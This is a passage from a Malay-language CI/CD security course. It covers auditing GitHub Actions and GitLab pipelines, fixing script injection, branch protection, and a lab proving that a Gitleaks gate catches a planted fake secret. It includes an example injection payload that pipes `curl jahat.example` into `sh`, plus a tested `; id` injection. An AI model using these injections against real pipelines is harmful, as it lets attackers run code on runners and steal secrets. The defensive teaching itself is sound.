**Cari kecacatan.** Penyelenggara baharu menambah langkah ini. Apa yang salah?

```yaml
- name: Sapa pengarang PR
  run: echo "Terima kasih ${{ github.event.pull_request.title }}"
```

<details>
<summary>Jawapan</summary>

Barisan 1 hingga 5 hampir di bahagian atas dan dalam setiap job. Kawalan 6 ialah langkah "Pasang cosign" dengan `sha256sum -c`.

Langkah baharu itu ialah **suntikan skrip**: `${{ ... }}` diganti **sebelum** shell berjalan, jadi tajuk PR seperti `"; curl jahat.example | sh; "` akan dijalankan sebagai arahan. Pembaikan: hantar melalui `env:` dan rujuk sebagai pemboleh ubah shell yang dipetik:

```yaml
- name: Sapa pengarang PR
  env:
    TAJUK: ${{ github.event.pull_request.title }}
  run: echo "Terima kasih $TAJUK"
```
</details>

**Langkah 1: fail `CODEOWNERS`.** Fail ini menamakan siapa yang mesti menyemak perubahan. `*` bermaksud semua fail; gantikan `NAMA_ANDA` dengan nama pengguna GitHub anda. Cipta dan tolak **sebelum** menghidupkan branch protection, kerana selepas itu anda tidak boleh menolak terus ke `main`:

```bash
mkdir -p .github
echo "* @NAMA_ANDA" > .github/CODEOWNERS
cat .github/CODEOWNERS
git add .github/CODEOWNERS
git commit -m "Tambah CODEOWNERS"
git push
```

**Sahkan.** Buka `.github/CODEOWNERS` di GitHub. Jika nama pengguna salah, GitHub memaparkan amaran pada fail itu (*Unknown owner*); betulkan dan tolak semula.

**Langkah 2: branch protection.** Dalam GitHub: **Settings → Branches → Add rule** (atau *Add branch ruleset*) untuk `main`. Hidupkan: *Require a pull request before merging*, *Require status checks to pass* (pilih `imbas`; ia hanya muncul dalam senarai selepas pipeline pernah berjalan) dan *Require review from Code Owners*.

Selepas ini tiada sesiapa (termasuk anda) boleh menolak terus ke `main`; semua perubahan melalui PR yang lulus `imbas`.

</div>

<div class="ci ci-gl" markdown="1">

**Audit.** Dalam `.gitlab-ci.yml`, cari bukti bagi setiap kawalan ini dan tulis nombor barisnya:

1. Setiap `image:` menggunakan versi tepat, bukan `latest`.
2. `default: timeout` ditetapkan.
3. Tiada secret dalam fail; semuanya pembolehubah projek (Masked dan Protected).
4. `workflow: rules` menghadkan pipeline kepada merge request dan cawangan lalai.
5. Job `imej` (yang memegang secret) hanya pada cawangan lalai.
6. cosign diambil daripada imej yang dikunci pada **digest**.

**Cari kecacatan.** Penyelenggara baharu menambah langkah ini pada pipeline merge request. Apa yang salah?

```yaml
sapa:
  script:
    - sh -c "echo Terima kasih $CI_MERGE_REQUEST_TITLE"
```

<details>
<summary>Jawapan</summary>

Barisan 1 hingga 6 ada di sepanjang fail: versi imej dalam `image:`, `default: timeout`, `workflow: rules`, `rules:` pada `imej`, dan `COSIGN_IMAGE` yang berdigest.

Langkah baharu itu ialah **suntikan skrip**. Shell luar menggantikan `$CI_MERGE_REQUEST_TITLE` ke dalam rentetan yang dihantar kepada `sh -c`, dan shell dalam kemudian **mentafsirnya sebagai arahan**. Kami menguji ini: merge request bertajuk `Betulkan; id` menjalankan `id` dalam job (`uid=0(root)`), manakala `echo "Terima kasih $CI_MERGE_REQUEST_TITLE"` (tanpa `sh -c`) hanya mencetak tajuk itu sebagai teks. Pembaikan: jangan guna `sh -c` atau `eval` dengan pembolehubah yang dikawal penyerang; rujuk sebagai `"$VAR"` yang dipetik terus dalam `script`.

```yaml
sapa:
  script:
    - echo "Terima kasih $CI_MERGE_REQUEST_TITLE"
```
</details>

**Secret dilindungi.** Kami juga menguji bahawa pembolehubah **Protected** tidak diberi kepada pipeline merge request daripada cawangan biasa: job yang mencetak `${RAHSIA_UJI:-kosong}` mencetak `kosong`. Itulah sebab `HARBOR_PASSWORD` dan kunci cosign anda dilindungi.

**Soket Docker.** Runner makmal memasang `/var/run/docker.sock` dalam setiap job. Soalan: apa yang boleh dilakukan oleh seorang yang boleh mengubah `.gitlab-ci.yml` pada runner itu?

<details>
<summary>Jawapan</summary>

Soket Docker memberi akses kepada daemon Docker hos. Sesiapa yang boleh mengubah pipeline boleh menjalankan kontena sebarangan pada hos (termasuk memasang `/` hos), membaca secret job lain, dan menghentikan atau mengganggu runner. Dalam produksi, gunakan runner tanpa soket dikongsi (cth `kaniko`/`buildah`, atau runner berasingan dan sementara untuk job binaan), dan hadkan siapa yang boleh mengubah pipeline pada cawangan dilindungi.
</details>

**Perlindungan cawangan.** Dalam GitLab:

1. **Settings → Repository → Protected branches**: untuk `main`, tetapkan **Allowed to push and merge** → *Maintainers* bagi gabung dan **No one** bagi push. Kami menguji bahawa `git push` terus ke `main` kemudian ditolak: `You are not allowed to push code to protected branches on this project`.
2. **Settings → Merge requests**: hidupkan **Pipelines must succeed**.

Selepas ini semua perubahan ke `main` melalui merge request, dan merge request itu hanya boleh digabung bila pipeline `imbas` lulus. Penguatkuasaan `CODEOWNERS` (kelulusan wajib daripada pemilik kod) ialah ciri GitLab peringkat berbayar (Premium); semak peringkat GitLab anda sebelum bergantung padanya.

</div>

---

## Makmal 6.5: Uji pintu

**Tujuan.** Pastikan pintu **benar-benar** menggagalkan pipeline.

1. Cipta cawangan dan tambah secret palsu:

   ```bash
   git switch -c uji-pintu
   APP_DIR=aspnet-app      # Trek B: APP_DIR=laravel-app
   echo 'api_key = "Zq8w3kLm2Pv9Xb7Nc4Rt6Yh1"' > "$APP_DIR/rahsia.txt"
   git add "$APP_DIR/rahsia.txt"
   git commit --no-verify -m "Uji pintu: tambah secret palsu"
   ```

   Hook pre-commit (Makmal 1.5, atau dipasang semula dalam 6.1 Langkah 0 jika anda bermula dengan folder baharu) menyekat commit ini; `--no-verify` melangkaunya untuk ujian ini sahaja. Ini meniru pembangun yang tiada hook atau melangkaunya. Hook hanya ada pada laptop, jadi pipeline mesti menangkap secret itu sendiri. Tolak cawangan itu: `git push -u origin uji-pintu` (GitHub dan GitLab).
2. Buka *pull request* (GitHub) atau *merge request* (GitLab) ke `main`. Lihat langkah/job Gitleaks (`secret-detection`): ia mesti **merah**.
3. Buang fail itu dalam commit baharu, tolak semula. **Adakah ia hijau?** Cuba dan perhatikan.

   ```bash
   git rm "$APP_DIR/rahsia.txt"
   git commit -m "Buang secret palsu"
   git push
   ```
4. Buang commit yang mengandungi secret daripada **sejarah** cawangan, dan tolak dengan paksa:

   ```bash
   git reset --hard HEAD~2          # buang commit "buang" dan commit "tambah"
   git push --force-with-lease
   ```

   Kini pintu mesti hijau.

<details>
<summary>Jawapan: kenapa langkah 3 masih merah?</summary>

Gitleaks mengimbas **sejarah** git (`gitleaks git`), bukan hanya fail semasa. Commit yang menambah secret masih ada dalam sejarah cawangan walaupun commit seterusnya membuang failnya, jadi pintu terus merah. Inilah sebabnya Modul 1 menekankan bahawa secret yang pernah di-commit mesti dianggap **bocor** dan **diputar** (rotate), bukan sekadar dibuang. Langkah 4 menulis semula sejarah cawangan ujian ini sahaja; pada cawangan yang dikongsi (atau selepas secret sampai ke `main`), cara yang betul ialah putar secret, kemudian tambah temuan itu ke baseline dengan alasan.

<div class="ci ci-gl" markdown="1">

**Nota GitLab.** Job `secret-detection` menggunakan `GIT_STRATEGY: clone`. Kami mendapati bahawa runner yang menggunakan semula folder kerja menyimpan rujukan lama (`refs/pipelines/*`) ke commit yang sudah anda buang dengan paksa, dan Gitleaks mengimbas semua rujukan, jadi pintu kekal merah walaupun cawangan anda sudah bersih. Clone baharu setiap kali menghapuskan kesan itu: dalam ujian kami, pintu menjadi hijau selepas langkah 4 hanya dengan tetapan ini. Pada GitHub Actions, runner yang dihoskan bermula bersih setiap kali.

</div>
</details>

Itu pasti memberi anda bukti bahawa pintu berfungsi: pintu yang tidak pernah diuji ialah andaian, bukan kawalan.

## Senarai semak Modul 6

- [ ] Repo saya di GitHub atau GitLab dengan pembolehubah dan secret yang diperlukan (di GitLab: `HARBOR_USER` tidak mengembangkan `$`, secret Masked dan Protected)
- [ ] Saya menandatangani dan mengesahkan imej Harbor dengan cosign, dan melihat SBOM dengan `cosign tree`
- [ ] Pipeline berjalan (job `imbas` dan `imej`); saya faham setiap langkah
- [ ] Saya mengenal pasti enam kawalan keselamatan dalam fail pipeline dan membetulkan contoh suntikan skrip
- [ ] Saya menghidupkan perlindungan cawangan `main` (status/pipeline wajib lulus)
- [ ] Saya membuktikan pintu Gitleaks menggagalkan pipeline dengan secret yang ditanam, dan faham kenapa membuang fail sahaja tidak memadai

## Rujukan

- Mengeraskan GitHub Actions: <https://docs.github.com/actions/security-guides/security-hardening-for-github-actions>
- Keselamatan pipeline GitLab: <https://docs.gitlab.com/ci/pipeline_security/>
- Pembolehubah CI/CD GitLab (masked, protected, raw): <https://docs.gitlab.com/ci/variables/>
- cosign: <https://docs.sigstore.dev/>
- SLSA: <https://slsa.dev>
- OWASP CI/CD Security Top 10: <https://owasp.org/www-project-top-10-ci-cd-security-risks/>
